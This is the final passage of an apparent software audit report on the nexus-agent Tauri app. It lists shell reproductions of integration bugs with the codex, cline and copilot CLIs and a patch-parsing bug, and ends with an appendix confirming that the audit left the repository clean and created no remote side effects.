# Run under a display (Xvfb on headless Linux):
GDK_BACKEND=x11 LIBGL_ALWAYS_SOFTWARE=1 ./src-tauri/target/debug/nexus-agent
# In UI: Settings -> Custom connection -> Base URL http://127.0.0.1:11434/v1, model any, send a message.
# Expected actual result: immediate red error:
# error deserializing scope: 'http://[::1]:*' is not a valid URL pattern: tokenizer error: invalid name; must be at least length 1 (at char 1)
# Local HTTP server receives 0 requests. Removing lines 44 and 47 of src-tauri/capabilities/default.json and rebuilding makes it succeed.
```

### 2. Codex `-a` failure on `codex exec` (real `codex` 0.180.0)
```bash
printf 'hello\n' | codex exec --json -s workspace-write -a never --skip-git-repo-check -
# exit code: 2
# stderr: error: unexpected argument '-a' found
```

### 3. Cline default stdin failure (real `cline` 3.0.77)
```bash
printf 'hello\n' | cline --json --auto-approve false
# exit code: 1, stdout: empty
# stderr: {"type":"error","message":"JSON output mode requires a prompt argument or piped stdin (interactive mode is unsupported)"}
```

### 4. Copilot `--yes` failure (real `copilot` 1.0.129)
```bash
copilot -p "say hi" --output-format json -s --no-ask-user --allow-all-tools --yes
# exit code: 1
# stderr: error: unexpected argument '--yes' found
```

### 5. Real `git diff` `apply_patch` failure (Node 22+, runs actual TS source)
Run in repo root with `node --experimental-strip-types` importing `src/lib/agentPatch.ts` (`parsePatchInput`, `applyFilePatch`): pass real `git diff` output (ends in `\n`) for a 3-line file → `parsePatchInput` produces a trailing `{type:' ', text:''}` context line and `applyFilePatch` returns `ok: false`. (Verified independently in Vitest and native Tauri E2E.)

---

## Appendix B — Audit Hygiene Confirmation

- **Audited checkout left clean:** `git status --short` produced **0 lines** (`GIT_STATUS_LINES=0`) at end of audit; `HEAD` remained `3e94d296dc6579c161e0a0b27dab8e5cf63c4fc9`.
- **Temporary test files removed:** `src/__tests__/zzAuditTemp*.test.ts` deleted; temporary `zz_audit_tests` Rust module removed from `src-tauri/src/agent_tools.rs` / `cli_runner.rs`; `src-tauri/src/lib.rs` and `src-tauri/capabilities/default.json` verified byte-identical (`diff -q`) to pristine backups. A final **pristine** `npx tauri build --debug --no-bundle` was rebuilt from clean sources (`PRISTINE_REBUILD_RC=0`) so even the local build artifact matches pristine source (no test bridge, original capabilities).
- **Final baseline re-verified on clean tree:** `npm test` → `NPM_TEST_RC=0` (74/74 passed), `cargo test --locked` → `CARGO_TEST_RC=0` (30/30 passed).
- **Temporary E2E test repositories deleted** (`/tmp/nexus-e2e-ws`, `/tmp/nexus-e2e-ws2`, `/tmp/zz-cli-shims`); no Xvfb, `nexus-agent`, Vite, or test Python processes left running (verified via `ps`).
- **No remote side effects:** Zero commits, tags, releases, issues, comments, or workflow runs created/modified by this audit. All GitHub queries used read-only GETs; local test repos lived only in scratch directories outside the repository.
- **Re-verification pass (2026-12-26) hygiene:** Checkout again `git status --short` **0 lines**, `HEAD` = `3e94d296...`, remote `main` unchanged; no temporary test modules/files present; `lib.rs`, `agent_tools.rs`, `cli_runner.rs` and `capabilities/default.json` byte-identical to pristine backups; `target/debug/nexus-agent` rebuilt pristine from clean sources at 11:45 (no bridge strings in binary); all re-run processes exited and no Xvfb/app/Vite/test processes remain.
